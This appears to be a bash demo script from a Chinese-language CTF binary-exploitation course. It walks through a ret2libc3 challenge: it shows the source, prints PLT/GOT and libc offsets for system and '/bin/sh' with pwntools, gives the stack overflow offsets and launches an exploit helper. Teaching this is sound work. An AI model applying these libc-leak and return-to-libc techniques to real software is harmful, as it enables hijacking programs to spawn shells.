#!/usr/bin/env bash
source "$(dirname "${BASH_SOURCE[0]}")/common.sh"

DIR="$CH/basic/ret2libc3"
cd "$DIR"

_title "6. ret2libc3：泄露 libc 地址后二次利用"

_cmd "cat ret2libc3.c"
cat ret2libc3.c
_pause

_cmd "程序符号与 libc 偏移"
python - <<'PY'
from pwn import *

elf = ELF('./ret2libc3_glibc223', checksec=False)
libc = ELF('./libc-2.23.so', checksec=False)

print("puts@plt              =", hex(elf.plt['puts']))
print("got[__libc_start_main] =", hex(elf.got['__libc_start_main']))
print("main                  =", hex(elf.symbols['main']))
print("libc __libc_start_main =", hex(libc.symbols['__libc_start_main']))
print("libc system           =", hex(libc.symbols['system']))
print("libc /bin/sh          =", hex(next(libc.search(b'/bin/sh'))))
PY
echo "第一次进入 main：偏移 0x70"
echo "puts 返回 main 后：偏移 0x68"
_pause

_run_exp "$DIR" 2
_pause
